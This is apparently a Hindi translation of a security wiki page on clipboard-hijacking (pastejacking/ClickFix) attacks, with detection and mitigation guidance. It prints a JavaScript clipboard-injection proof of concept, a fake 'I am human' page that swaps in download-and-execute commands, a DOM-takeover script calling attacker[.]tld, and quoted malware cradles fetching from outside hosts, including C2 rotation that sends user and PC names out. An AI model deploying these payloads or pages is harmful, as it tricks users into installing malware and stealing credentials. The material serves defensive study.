# <span class="translation-source-anchor" id="clipboard-hijacking-pastejacking-attacks"></span>क्लिपबोर्ड हाइजैकिंग (पेस्टजैकिंग) हमले

{{#include ../../banners/hacktricks-training.md}}

> “वह चीज़ कभी पेस्ट न करें जिसे आपने खुद कॉपी नहीं किया हो।” – पुरानी, लेकिन अब भी सही सलाह

## <span class="translation-source-anchor" id="overview"></span>अवलोकन

क्लिपबोर्ड हाइजैकिंग – जिसे *पेस्टजैकिंग* भी कहा जाता है – इस बात का फ़ायदा उठाती है कि उपयोगकर्ता आम तौर पर कमांड की जाँच किए बिना उन्हें कॉपी-पेस्ट कर देते हैं। कोई दुर्भावनापूर्ण वेब पेज (या JavaScript चलाने में सक्षम कोई भी संदर्भ, जैसे Electron या डेस्कटॉप ऐप्लिकेशन) प्रोग्राम के ज़रिए हमलावर के नियंत्रण वाला टेक्स्ट सिस्टम क्लिपबोर्ड में डाल देता है। पीड़ितों को, आम तौर पर सावधानी से तैयार किए गए सोशल-इंजीनियरिंग निर्देशों के ज़रिए, **Win + R** (रन डायलॉग), **Win + X** (क्विक ऐक्सेस / PowerShell) दबाने, या टर्मिनल खोलकर क्लिपबोर्ड की सामग्री *पेस्ट* करने के लिए उकसाया जाता है, जिससे मनमाने कमांड तुरंत निष्पादित हो जाते हैं।

चूँकि **कोई फ़ाइल डाउनलोड नहीं होती और न ही कोई अटैचमेंट खोला जाता है**, यह तकनीक उन अधिकांश ईमेल और वेब-सामग्री सुरक्षा नियंत्रणों को दरकिनार कर देती है जो अटैचमेंट, मैक्रो या सीधे कमांड निष्पादन पर नज़र रखते हैं। इसलिए यह हमला ऐसे फ़िशिंग अभियानों में लोकप्रिय है जो NetSupport RAT, Latrodectus loader या Lumma Stealer जैसे आम मैलवेयर परिवार फैलाते हैं।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="wallet-address-replacement-clippers"></span>वॉलेट पते बदलने वाले क्लिपर

**क्लिपबोर्ड हाइजैकिंग** का एक अन्य रूप कमांड पेस्ट नहीं करता: यह तब तक इंतज़ार करता है जब तक पीड़ित **क्रिप्टोकरेंसी वॉलेट का पता** कॉपी न कर ले, फिर पेस्ट करने से ठीक पहले चुपके से उसे हमलावर के नियंत्रण वाले पते से बदल देता है। यह लंबे वॉलेट फ़ॉर्मैट के विरुद्ध विशेष रूप से प्रभावी है, क्योंकि उपयोगकर्ता अक्सर सिर्फ़ शुरुआती और आख़िरी अक्षरों की जाँच करते हैं।<sup>[[8]](#references)</sup>

वास्तविक दुनिया में आम तौर पर दिखने वाली विशेषताएँ:
- **पतला लोडर + भीतर छिपा पेलोड**: दिखाई देने वाला ऐप/एक्ज़ीक्यूटेबल किसी वैध ट्रेडिंग या “मुनाफ़े” वाले टूल जैसा लगता है, जबकि असली क्लिपर बंडल में और गहराई में छिपा होता है (उदाहरण के लिए, कोई .NET loader भीतर मौजूद Rust payload को लॉन्च करता है)।
- **Regex-आधारित प्रतिस्थापन**: मैलवेयर `bc1...`, `1...`, `3...`, `0x...`, `addr1...`, `DdzFF...`, `ltc...`, `T...`, `r...` जैसी स्ट्रिंग से मेल खाता है, या सामान्य **44-अक्षरों वाली Solana-जैसी** स्ट्रिंगों से भी, और उन्हें हमलावर के वॉलेट पतों से बदल देता है।
- **बड़े पैमाने पर वॉलेट बदलना**: Windows के आधुनिक नमूनों में हर मुद्रा के लिए एक ही स्थिर पते के बजाय बदलने के लिए **हज़ारों** वॉलेट पते शामिल हो सकते हैं, जिससे हर चोरी के बाद वॉलेट की प्रतिष्ठा को होने वाला नुकसान कम होता है।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="windows-clipper-flow"></span>Windows क्लिपर की कार्यप्रणाली

एक आम कार्यान्वयन में **`AddClipboardFormatListener`** के साथ पंजीकृत एक छिपी हुई विंडो होती है। क्लिपबोर्ड अपडेट होने पर, मैलवेयर आम तौर पर ये फ़ंक्शन कॉल करता है:<sup>[[8]](#references)</sup>
- **`OpenClipboard`** → क्लिपबोर्ड के मौजूदा डेटा तक पहुँचें।
- **`GetClipboardData`** → टेक्स्ट पढ़ें।
- **`EmptyClipboard`** + **`SetClipboardData`** → वॉलेट स्ट्रिंग को हमलावर के पते से बदलें।

क्लिपर में अक्सर दिखने वाले न्यूनतम हंटिंग regex:

```regex
\b(bc1)[A-Za-z0-9]{26,45}\b
\b(1)[A-Za-z0-9]{26,35}\b
\b(3)[A-Za-z0-9]{26,35}\b
\b(0x)[A-Za-z0-9]{40,46}\b
\b(addr1)[A-Za-z0-9]{26,108}\b
\b[A-Za-z0-9]{44}\b
```

प्रभाव डालने के लिए उपयोगकर्ता-स्तर की पर्सिस्टेंस ही पर्याप्त है। देखा गया एक पैटर्न यह है:<sup>[[8]](#references)</sup>
- पेलोड को **`%APPDATA%\silke\silke.exe`** में कॉपी करें
- **स्टार्टअप-फ़ोल्डर LNK** को `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\` में बनाएँ

पहचान के तरीके:
- ऐसी प्रक्रियाएँ जो लगातार क्लिपबोर्ड API का उपयोग करती हैं और साथ ही `%APPDATA%` तथा उपयोगकर्ता के **स्टार्टअप** फ़ोल्डर में लिखती हैं।
- नए LNK/एक्ज़ीक्यूटेबल बनाने के बाद वॉलेट-पते को क्लिपबोर्ड में बार-बार लिखना।
- ऐसे आर्काइव या नकली-सॉफ़्टवेयर बंडल जिनमें कई अनुपयोगी फ़ाइलें हों और साथ में एक छोटा लॉन्चर हो, जो नेस्टेड बाइनरी शुरू करता हो।

### <span class="translation-source-anchor" id="macos-social-engineered-quarantine-removal--launchagent-persistence"></span>macOS पर सोशल इंजीनियरिंग से क्वारंटीन हटाना + LaunchAgent के ज़रिए स्थायित्व

macOS पर, कुछ अभियान **`unlocker.command`** हेल्पर देते हैं और पीड़ित को निर्देश देते हैं कि अगर Gatekeeper कहे कि ऐप क्षतिग्रस्त है या किसी अज्ञात डेवलपर का है, तो उस पर राइट-क्लिक करके → **खोलें**। स्क्रिप्ट बस क्वारंटीन हटाती है और पास के `.app` को लॉन्च करती है:<sup>[[8]](#references)</sup>

```bash
/usr/bin/xattr -cr "$chosen"
/usr/bin/open "$chosen"
```

यह Gatekeeper का **एक्सप्लॉइट नहीं** है; यह **सोशल इंजीनियरिंग से किया गया क्वारंटीन बायपास** है, जो इस तथ्य का दुरुपयोग करता है कि Gatekeeper के फ़ैसले `com.apple.quarantine` xattr पर निर्भर करते हैं।<sup>[[8]](#references)</sup>

चलने के बाद, क्लिपर मौजूदा उपयोगकर्ता के रूप में स्थायी रूप से चलने के लिए यह लिख सकता है:<sup>[[8]](#references)</sup>
- **`~/launch.sh`** – रैपर स्क्रिप्ट
- **`~/Library/LaunchAgents/com.example..plist`** – `RunAtLoad` और `KeepAlive` वाला LaunchAgent

रक्षा के लिए एक उपयोगी बात यह है कि कुछ नमूनों में **अपने-आप को ठीक करने वाला वॉचडॉग** होता है, जो हर ~30 सेकंड में LaunchAgent और रैपर को फिर से लिखता है। यदि आप चल रही प्रक्रिया को **बंद किए बिना** पहले plist हटाते हैं, तो मैलवेयर उसे तुरंत फिर से बना सकता है।<sup>[[8]](#references)</sup> सुरक्षित सफ़ाई का क्रम:
1. चल रही क्लिपर प्रक्रिया को बंद करें।
2. LaunchAgent plist को अनलोड/हटाएँ।
3. `~/launch.sh` और कॉपी किए गए पेलोड को हटाएँ।

### <span class="translation-source-anchor" id="delivery-note-fake-reputation-as-a-force-multiplier"></span>वितरण संबंधी टिप्पणी: नकली प्रतिष्ठा का प्रभाव बढ़ाने वाले कारक के रूप में उपयोग

इस परिवार के मैलवेयर तकनीकी रूप से सरल रह सकते हैं, जबकि **वितरण परत** मुख्य काम करती है: GitHub पर नकली स्टार/फ़ोर्क, SourceForge पर समीक्षाएँ/डाउनलोड, YouTube ट्यूटोरियल पर टिप्पणियाँ/व्यू, और VirusTotal पर विश्वसनीय दिखने वाली टिप्पणियों/वोटों का उपयोग बाइनरी को चलाने से पहले भरोसेमंद दिखाने के लिए किया जाता है।<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="forced-copy-buttons-and-hidden-payloads-macos-one-liners"></span>ज़बरन कॉपी बटन और छिपे हुए पेलोड (macOS वन-लाइनर)

कुछ macOS इन्फ़ोस्टीलर इंस्टॉलर साइटों (जैसे Homebrew) की नकल करते हैं और **“कॉपी” बटन का उपयोग अनिवार्य करते हैं** , ताकि उपयोगकर्ता केवल दिखाई देने वाले पाठ को चुन न सकें। क्लिपबोर्ड में अपेक्षित इंस्टॉलर कमांड के साथ जोड़ा गया Base64 पेलोड (जैसे, `...; echo <b64> | base64 -d | sh`) होता है, इसलिए एक बार पेस्ट करने से दोनों चल जाते हैं, जबकि UI अतिरिक्त चरण को छिपा देता है।<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="javascript-proof-of-concept"></span>JavaScript प्रूफ़-ऑफ़-कॉन्सेप्ट

```html
<!-- Any user interaction (click) is enough to grant clipboard write permission in modern browsers -->
<button id="fix" onclick="copyPayload()">Fix the error</button>
<script>
function copyPayload() {
  const payload = `powershell -nop -w hidden -enc <BASE64-PS1>`; // hidden PowerShell one-liner
  navigator.clipboard.writeText(payload)
    .then(() => alert('Now press  Win+R , paste and hit Enter to fix the problem.'));
}
</script>
```

पुराने अभियानों में `document.execCommand('copy')` का उपयोग होता था; नए अभियान असिंक्रोनस **Clipboard API** (`navigator.clipboard.writeText`) पर निर्भर करते हैं।<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="the-clickfix--clearfake-flow"></span>ClickFix / ClearFake का क्रम

1. उपयोगकर्ता टाइपोस्क्वैट किए गए या समझौता किए गए साइट पर जाता है (उदा. `docusign.sa[.]com`)
2. इंजेक्ट किया गया **ClearFake** JavaScript एक `unsecuredCopyToClipboard()` हेल्पर को कॉल करता है, जो चुपचाप क्लिपबोर्ड में Base64-एन्कोडेड PowerShell वन-लाइनर सहेजता है।
3. HTML निर्देश पीड़ित से कहते हैं: *“**Win + R** दबाएँ, कमांड पेस्ट करें और समस्या हल करने के लिए Enter दबाएँ।”*
4. `powershell.exe` चलता है और एक आर्काइव डाउनलोड करता है, जिसमें एक वैध एक्ज़ीक्यूटेबल और एक दुर्भावनापूर्ण DLL होता है (क्लासिक DLL साइडलोडिंग)।
5. लोडर अतिरिक्त चरणों को डिक्रिप्ट करता है, शेलकोड इंजेक्ट करता है और पर्सिस्टेंस स्थापित करता है (उदा. शेड्यूल किया गया टास्क) – और अंततः NetSupport RAT / Latrodectus / Lumma Stealer चलाता है।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="example-netsupport-rat-chain"></span>NetSupport RAT चेन का उदाहरण

```powershell
powershell -nop -w hidden -enc <Base64>
# ↓ Decodes to:
Invoke-WebRequest -Uri https://evil.site/f.zip -OutFile %TEMP%\f.zip ;
Expand-Archive %TEMP%\f.zip -DestinationPath %TEMP%\f ;
%TEMP%\f\jp2launcher.exe             # Sideloads msvcp140.dll
```

* `jp2launcher.exe` (वैध Java WebStart) अपनी डायरेक्टरी में `msvcp140.dll` खोजता है।
* दुर्भावनापूर्ण DLL **GetProcAddress** का उपयोग करके APIs को गतिशील रूप से हल करता है, **curl.exe** के ज़रिए दो बाइनरी (`data_3.bin`, `data_4.bin`) डाउनलोड करता है, उन्हें रोलिंग XOR कुंजी `"https://google.com/"` से डिक्रिप्ट करता है, अंतिम शेलकोड इंजेक्ट करता है और **client32.exe** (NetSupport RAT) को `C:\ProgramData\SecurityCheck_v1\` में अनज़िप करता है।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="latrodectus-loader"></span>Latrodectus लोडर

```
powershell -nop -enc <Base64>  # Cloud Identificator: 2031
```

1. **curl.exe** से `la.txt` डाउनलोड करता है
2. **cscript.exe** के भीतर JScript डाउनलोडर चलाता है
3. एक MSI पेलोड प्राप्त करता है → हस्ताक्षरित एप्लिकेशन के साथ `libcef.dll` डालता है → DLL साइडलोडिंग → शेलकोड → Latrodectus।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="lumma-stealer-via-mshta"></span>MSHTA के ज़रिए Lumma Stealer

```
mshta https://iplogger.co/xxxx =+\\xxx
```

**mshta** कॉल एक छिपी हुई PowerShell स्क्रिप्ट लॉन्च करता है, जो `PartyContinued.exe` प्राप्त करती है और `Boat.pst` (CAB) निकालती है, `AutoIt3.exe` को `extrac32` और फ़ाइलों को जोड़कर फिर से बनाती है, और अंत में एक `.a3x` स्क्रिप्ट चलाती है, जो ब्राउज़र क्रेडेंशियल्स को `sumeriavgv.digital` पर बाहर भेजती है।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="clickfix-clipboard--powershell--js-eval--startup-lnk-with-rotating-c2-purehvnc"></span>ClickFix: क्लिपबोर्ड → PowerShell → JS eval → घूमते C2 वाला Startup LNK (PureHVNC)

कुछ ClickFix अभियान फ़ाइल डाउनलोड को पूरी तरह छोड़ देते हैं और पीड़ितों को ऐसा वन-लाइनर पेस्ट करने का निर्देश देते हैं, जो WSH के ज़रिए JavaScript प्राप्त करके चलाता है, उसे पर्सिस्ट करता है और रोज़ाना C2 बदलता है। देखी गई चेन का उदाहरण:<sup>[[3]](#references)</sup>

```powershell
powershell -c "$j=$env:TEMP+'\a.js';sc $j 'a=new 
ActiveXObject(\"MSXML2.XMLHTTP\");a.open(\"GET\",\"63381ba/kcilc.ellrafdlucolc//:sptth\".split(\"\").reverse().join(\"\"),0);a.send();eval(a.responseText);';wscript $j" Prеss Entеr
```

मुख्य विशेषताएँ
- सतही जाँच को विफल करने के लिए रनटाइम पर अस्पष्ट किया गया URL उलट दिया जाता है।
- JavaScript Startup LNK (WScript/CScript) के ज़रिए स्वयं को पर्सिस्ट करता है और मौजूदा दिन के आधार पर C2 चुनता है – जिससे डोमेन तेज़ी से बदल सकता है।<sup>[[3]](#references)</sup>

तारीख के आधार पर C2 बदलने के लिए इस्तेमाल किया गया न्यूनतम JS अंश:<sup>[[3]](#references)</sup>
```js
function getURL() {
    var C2_domain_list = ['stathub.quest','stategiq.quest','mktblend.monster','dsgnfwd.xyz','dndhub.xyz'];
    var current_datetime = new Date().getTime();
    var no_days = getDaysDiff(0, current_datetime);
    return 'https://'
        + getListElement(C2_domain_list, no_days)
        + '/Y/?t=' + current_datetime
        + '&v=5&p=' + encodeURIComponent(user_name + '_' + pc_name + '_' + first_infection_datetime);
}
```

अगला चरण आमतौर पर ऐसा लोडर तैनात करता है जो पर्सिस्टेंस स्थापित करता है और RAT (उदा., PureHVNC) लाता है; अक्सर यह TLS को हार्डकोड किए गए सर्टिफिकेट से पिन करता है और ट्रैफ़िक को खंडों में बाँटता है।<sup>[[3]](#references)</sup>

इस वैरिएंट के लिए विशिष्ट पहचान के विचार
- प्रोसेस ट्री: `explorer.exe` → `powershell.exe -c` → `wscript.exe <temp>\a.js` (या `cscript.exe`)।
- स्टार्टअप आर्टिफ़ैक्ट: `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` में LNK, जो `%TEMP%`/`%APPDATA%` के अंतर्गत JS पथ के साथ WScript/CScript चलाता है।
- रजिस्ट्री/RunMRU और कमांड-लाइन टेलीमेट्री में `.split('').reverse().join('')` या `eval(a.responseText)` मौजूद होना।
- लंबी कमांड लाइन के बिना लंबी स्क्रिप्ट भेजने के लिए बड़े stdin पेलोड के साथ बार-बार `powershell -NoProfile -NonInteractive -Command -` चलाना।
- शेड्यूल्ड टास्क, जो बाद में अपडेटर-जैसे दिखने वाले टास्क/पथ के अंतर्गत `regsvr32 /s /i:--type=renderer "%APPDATA%\Microsoft\SystemCertificates\<name>.dll"` जैसे LOLBins चलाते हैं (उदा., `\GoogleSystem\GoogleUpdater`)।

खतरे की तलाश
- रोज़ाना बदलने वाले C2 होस्टनाम और URL, जिनमें `.../Y/?t=<epoch>&v=5&p=<encoded_user_pc_firstinfection>` पैटर्न हो।
- क्लिपबोर्ड में लिखने की घटनाओं के बाद Win+R पेस्ट और तुरंत `powershell.exe` निष्पादन के बीच सहसंबंध स्थापित करें।

ब्लू टीम क्लिपबोर्ड, प्रोसेस निर्माण और रजिस्ट्री टेलीमेट्री को मिलाकर पेस्टजैकिंग के दुरुपयोग का सटीक पता लगा सकती हैं:

* Windows रजिस्ट्री: `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` **Win + R** कमांड का इतिहास रखता है—असामान्य Base64 / अस्पष्ट प्रविष्टियाँ खोजें।
* सुरक्षा इवेंट ID **4688** (प्रोसेस निर्माण), जहाँ `ParentImage` == `explorer.exe` और `NewProcessName` इनमें से हो: { `powershell.exe`, `wscript.exe`, `mshta.exe`, `curl.exe`, `cmd.exe` }।
* संदिग्ध 4688 इवेंट से ठीक पहले `%LocalAppData%\Microsoft\Windows\WinX\` या अस्थायी फ़ोल्डरों में फ़ाइलें बनने के लिए इवेंट ID **4663**।
* EDR क्लिपबोर्ड सेंसर (यदि उपलब्ध हों)—`Clipboard Write` के तुरंत बाद नई PowerShell प्रोसेस शुरू होने का सहसंबंध स्थापित करें।

## <span class="translation-source-anchor" id="iuam-style-verification-pages-clickfix-generator-clipboard-copy-to-console--os-aware-payloads"></span>IUAM-शैली के सत्यापन पेज (ClickFix Generator): क्लिपबोर्ड से कंसोल में कॉपी करना + OS-अनुकूल पेलोड

हाल के अभियान नकली CDN/ब्राउज़र सत्यापन पेज ("Just a moment…", IUAM-शैली) बड़े पैमाने पर बनाते हैं, जो उपयोगकर्ताओं को अपने क्लिपबोर्ड से OS-विशिष्ट कमांड कॉपी करके नेटिव कंसोल में डालने के लिए मजबूर करते हैं। इससे निष्पादन ब्राउज़र सैंडबॉक्स से बाहर चला जाता है और यह Windows तथा macOS, दोनों पर काम करता है।<sup>[[4]](#references)</sup>

बिल्डर-जनरेटेड पेजों की प्रमुख विशेषताएँ
- पेलोड को अनुकूल बनाने के लिए `navigator.userAgent` के माध्यम से OS का पता लगाना (Windows PowerShell/CMD बनाम macOS Terminal)। भ्रम बनाए रखने के लिए असमर्थित OS पर वैकल्पिक भ्रामक सामग्री/निष्क्रिय क्रियाएँ।
- सामान्य UI क्रियाओं (चेकबॉक्स/Copy) पर क्लिपबोर्ड में अपने-आप कॉपी करना, जबकि दिखाई देने वाला टेक्स्ट क्लिपबोर्ड की सामग्री से अलग हो सकता है।
- मोबाइल पर रोक और चरण-दर-चरण निर्देशों वाला पॉपओवर: Windows → Win+R→paste→Enter; macOS → Terminal खोलें→paste→Enter।
- वैकल्पिक अस्पष्टता और एकल-फ़ाइल इंजेक्टर, जो संक्रमित साइट के DOM को Tailwind-स्टाइल वाले सत्यापन UI से बदल देता है (नया डोमेन पंजीकृत करने की आवश्यकता नहीं)।<sup>[[4]](#references)</sup>

उदाहरण: क्लिपबोर्ड में अंतर + OS-अनुकूल शाखाकरण
```html
<div class="space-y-2">
  <label class="inline-flex items-center space-x-2">
    <input id="chk" type="checkbox" class="accent-blue-600"> <span>I am human</span>
  </label>
  <div id="tip" class="text-xs text-gray-500">If the copy fails, click the checkbox again.</div>
</div>
<script>
const ua = navigator.userAgent;
const isWin = ua.includes('Windows');
const isMac = /Mac|Macintosh|Mac OS X/.test(ua);
const psWin = `powershell -nop -w hidden -c "iwr -useb https://example[.]com/cv.bat|iex"`;
const shMac = `nohup bash -lc 'curl -fsSL https://example[.]com/p | base64 -d | bash' >/dev/null 2>&1 &`;
const shown = 'copy this: echo ok';            // benign-looking string on screen
const real = isWin ? psWin : (isMac ? shMac : 'echo ok');

function copyReal() {
  // UI shows a harmless string, but clipboard gets the real command
  navigator.clipboard.writeText(real).then(()=>{
    document.getElementById('tip').textContent = 'Now press Win+R (or open Terminal on macOS), paste and hit Enter.';
  });
}

document.getElementById('chk').addEventListener('click', copyReal);
</script>
```

macOS पर शुरुआती रन की स्थायित्व
- टर्मिनल बंद होने के बाद भी निष्पादन जारी रखने और दिखाई देने वाले आर्टिफ़ैक्ट कम करने के लिए `nohup bash -lc '<fetch | base64 -d | bash>' >/dev/null 2>&1 &` का उपयोग करें।<sup>[[4]](#references)</sup>

संक्रमित साइटों पर पेज को वहीं अपने कब्ज़े में लेना
```html
<script>
(async () => {
  const html = await (await fetch('https://attacker[.]tld/clickfix.html')).text();
  document.documentElement.innerHTML = html;                 // overwrite DOM
  const s = document.createElement('script');
  s.src = 'https://cdn.tailwindcss.com';                     // apply Tailwind styles
  document.head.appendChild(s);
})();
</script>
```

IUAM-शैली के प्रलोभनों के लिए विशिष्ट पहचान और हंटिंग के विचार
- वेब: ऐसे पेज जो Clipboard API को सत्यापन विजेट से जोड़ते हैं; प्रदर्शित टेक्स्ट और क्लिपबोर्ड पेलोड के बीच अंतर; संदिग्ध संदर्भों में `navigator.userAgent` ब्रांचिंग; Tailwind + सिंगल-पेज प्रतिस्थापन।
- Windows एंडपॉइंट: ब्राउज़र इंटरैक्शन के तुरंत बाद `explorer.exe` → `powershell.exe`/`cmd.exe`; `%TEMP%` से बैच/MSI इंस्टॉलर चलाए जाना।
- macOS एंडपॉइंट: ब्राउज़र घटनाओं के आसपास Terminal/iTerm द्वारा `bash`/`curl`/`base64 -d` को `nohup` के साथ शुरू करना; टर्मिनल बंद होने के बाद भी बैकग्राउंड जॉब चलते रहना।
- `RunMRU` Win+R इतिहास और क्लिपबोर्ड लेखन को उसके बाद बनने वाली कंसोल प्रक्रियाओं से सहसंबंधित करें।

सहायक तकनीकों के लिए यह भी देखें

{{#ref}}
clone-a-website.md
{{#endref}}

{{#ref}}
homograph-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="2026-fake-captcha--clickfix-evolutions-clearfake-scarlet-goldfinch"></span>2026 में नकली CAPTCHA / ClickFix के नए रूप (ClearFake, Scarlet Goldfinch)

- ClearFake, WordPress साइटों को संक्रमित करना जारी रखता है और ऐसा लोडर JavaScript डालता है जो बाहरी होस्ट (Cloudflare Workers, GitHub/jsDelivr) को जोड़ता है और यहां तक कि ब्लॉकचेन “etherhiding” कॉल भी करता है (उदाहरण के लिए, वर्तमान प्रलोभन लॉजिक प्राप्त करने के लिए Binance Smart Chain API एंडपॉइंट्स, जैसे `bsc-testnet.drpc[.]org`, पर POST अनुरोध)। हाल के ओवरले में नकली CAPTCHA का खूब इस्तेमाल होता है, जो उपयोगकर्ताओं को कुछ डाउनलोड करने के बजाय एक पंक्ति का कमांड कॉपी/पेस्ट करने का निर्देश देते हैं (T1204.004)।<sup>[[6]](#references)</sup>
- प्रारंभिक निष्पादन का काम अब अधिकाधिक हस्ताक्षरित स्क्रिप्ट होस्ट/LOLBAS को सौंपा जा रहा है। जनवरी 2026 की चेन में पहले इस्तेमाल होने वाले `mshta` की जगह अंतर्निहित `SyncAppvPublishingServer.vbs` का इस्तेमाल किया गया, जिसे `WScript.exe` के ज़रिए चलाकर दूरस्थ सामग्री प्राप्त करने हेतु PowerShell-जैसे आर्ग्युमेंट और अलियास/वाइल्डकार्ड दिए गए:<sup>[[6]](#references)</sup>

```cmd
"C:\WINDOWS\System32\WScript.exe" "C:\WINDOWS\system32\SyncAppvPublishingServer.vbs" "n;&(gal i*x)(&(gcm *stM*) 'cdn.jsdelivr[.]net/gh/grading-chatter-dock73/vigilant-bucket-gui/p1lot')"
```

  - `SyncAppvPublishingServer.vbs` हस्ताक्षरित है और सामान्यतः App-V द्वारा इस्तेमाल किया जाता है; `WScript.exe` और असामान्य आर्ग्युमेंट (`gal`/`gcm` अलियास, वाइल्डकार्ड वाले cmdlet, jsDelivr URL) के साथ मिलकर यह ClearFake के लिए उच्च-सिग्नल वाला LOLBAS चरण बन जाता है।<sup>[[6]](#references)</sup>
- फरवरी 2026 के नकली CAPTCHA पेलोड फिर से पूरी तरह PowerShell डाउनलोड क्रैडल पर आ गए। दो सक्रिय उदाहरण:<sup>[[6]](#references)</sup>

```powershell
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -c iex(irm 158.94.209[.]33 -UseBasicParsing)
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w h -c "$w=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$w.Open('GET','https[:]//cdn[.]jsdelivr[.]net/gh/www1day7/msdn/fase32',0);$w.Send();$f=$env:TEMP+'\FVL.ps1';$w.ResponseText>$f;powershell -w h -ep bypass -f $f"
```

  - पहली चेन मेमोरी में `iex(irm ...)` ग्रैबर चलाती है; दूसरी `WinHttp.WinHttpRequest.5.1` के ज़रिए स्टेजिंग करती है, अस्थायी `.ps1` लिखती है, फिर छिपी विंडो में `-ep bypass` के साथ उसे लॉन्च करती है।<sup>[[6]](#references)</sup>

इन वैरिएंट के लिए पहचान/हंटिंग सुझाव
- प्रोसेस वंशावली: ब्राउज़र → `explorer.exe` → क्लिपबोर्ड लेखन/Win+R के तुरंत बाद `wscript.exe ...SyncAppvPublishingServer.vbs` या PowerShell क्रैडल।
- कमांड-लाइन कीवर्ड: `SyncAppvPublishingServer.vbs`, `WinHttp.WinHttpRequest.5.1`, `-UseBasicParsing`, `%TEMP%\FVL.ps1`, jsDelivr/GitHub/Cloudflare Worker डोमेन, या रॉ IP `iex(irm ...)` पैटर्न।
- नेटवर्क: वेब ब्राउज़िंग के तुरंत बाद स्क्रिप्ट होस्ट/PowerShell से CDN worker होस्ट या ब्लॉकचेन RPC एंडपॉइंट्स को आउटबाउंड कनेक्शन।
- फ़ाइल/रजिस्ट्री: `%TEMP%` के अंतर्गत अस्थायी `.ps1` बनना, साथ ही इन एक-पंक्ति कमांड वाले RunMRU एंट्री; बाहरी URL या अस्पष्ट अलियास स्ट्रिंग के साथ चलने वाले हस्ताक्षरित-स्क्रिप्ट LOLBAS (WScript/cscript/mshta) पर ब्लॉक/अलर्ट करें।

## <span class="translation-source-anchor" id="june-2026-clickfix-tradecraft-paste-telemetry-fake-verification-comments-and-lolbin-chaining"></span>जून 2026 की ClickFix तकनीक: पेस्ट टेलीमेट्री, नकली सत्यापन टिप्पणियां और LOLBin चेनिंग

हाल की Red Canary टेलीमेट्री से पता चलता है कि स्थिर संकेत **कोई एक सटीक कमांड नहीं**, बल्कि **उपयोगकर्ता की सहायता से पेस्ट करके चलाना**, **विश्वसनीय इंटरप्रेटर/LOLBins**, **छिपे हुए फ़्लैग**, **दूरस्थ सामग्री प्राप्त करना**, और **तुरंत निष्पादन** का संयोजन है।<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="notable-operator-patterns"></span>ऑपरेटर के उल्लेखनीय पैटर्न

- **पेस्ट-पुष्टिकरण टेलीमेट्री**: कुछ पेलोड वास्तविक चरण से पहले `curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST ... /api/metrics/run?event=pasted` को कॉल करते हैं। इससे उपयोगकर्ता की सहभागिता की पुष्टि होती है, जबकि विंडो छोटी और शांत रहती है।
- **नकली सत्यापन टिप्पणियाँ**: PowerShell की वन-लाइनर कमांडों में `# Security check ✔️ I'm not a robot Verification ID: 138105` जैसी स्ट्रिंग जोड़ी जा सकती हैं, ताकि Run / `cmd.exe` / PowerShell इतिहास में चिपकाए जाने के बाद भी कमांड CAPTCHA से संबंधित दिखाई दे।
- **डायनामिक URL पुनर्निर्माण**: `iex(irm(('ccud'+'mcx')+('.x'+'yz/u')))` कमांड लाइन में स्थिर URL से बचता है, जबकि मेमोरी में डाउनलोड और निष्पादन करता है।
- **छद्मवेशी इंस्टॉलर निष्पादन**: `"C:\WINDOWS\system32\msIeXec.exe" -PAcKᵃGE http://... /Q` फ़्लैग में असामान्य बड़े-छोटे अक्षरों के उपयोग और यूनिकोड-जैसे वर्णों का दुरुपयोग करता है, ताकि भंगुर पहचान प्रणालियों को चकमा देते हुए यह `msiexec.exe` जैसा दिखे।
- **कैरेट-एस्केप वाली LOLBin श्रृंखलाएँ**: `cmd.exe` `^` एस्केप का उपयोग करके कीवर्ड छिपा सकता है (`s^t^a^r^t`, `^c^u^r^l^`, `^m^s^h^t^a^`), नेस्टेड शेल को न्यूनतम करके शुरू कर सकता है, हमलावर की सामग्री को `.pdf` जैसे हानिरहित एक्सटेंशन से सहेज सकता है, और फिर उसे `mshta` के ज़रिए निष्पादित कर सकता है।<sup>[[7]](#references)</sup>
## <span class="translation-source-anchor" id="mitigations"></span>निवारण

1. ब्राउज़र को अधिक सुरक्षित बनाना – क्लिपबोर्ड पर लिखने की पहुँच बंद करें (`dom.events.asyncClipboard.clipboardItem` आदि) या उपयोगकर्ता की कार्रवाई अनिवार्य करें।
2. सुरक्षा जागरूकता – उपयोगकर्ताओं को संवेदनशील कमांड *टाइप* करना या पहले उन्हें टेक्स्ट एडिटर में चिपकाना सिखाएँ।
3. PowerShell Constrained Language Mode / Execution Policy और Application Control का उपयोग करके मनमानी वन-लाइनर कमांडों को रोकें।
4. नेटवर्क नियंत्रण – ज्ञात पेस्टजैकिंग और मैलवेयर C2 डोमेन पर आउटबाउंड अनुरोधों को रोकें।

## <span class="translation-source-anchor" id="related-tricks"></span>संबंधित तरकीबें

* **Discord Invite Hijacking** अक्सर उपयोगकर्ताओं को किसी दुर्भावनापूर्ण सर्वर में फँसाने के बाद इसी ClickFix तरीके का दुरुपयोग करता है:
  
{{#ref}}
  discord-invite-hijacking.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [क्लिक को ठीक करें: ClickFix हमले के तरीके को रोकना](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/)
- [2] [Pastejacking PoC – GitHub](https://github.com/dxa4481/Pastejacking)
- [3] [Check Point Research – शुद्ध परदे के पीछे: RAT से बिल्डर और फिर कोडर तक](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
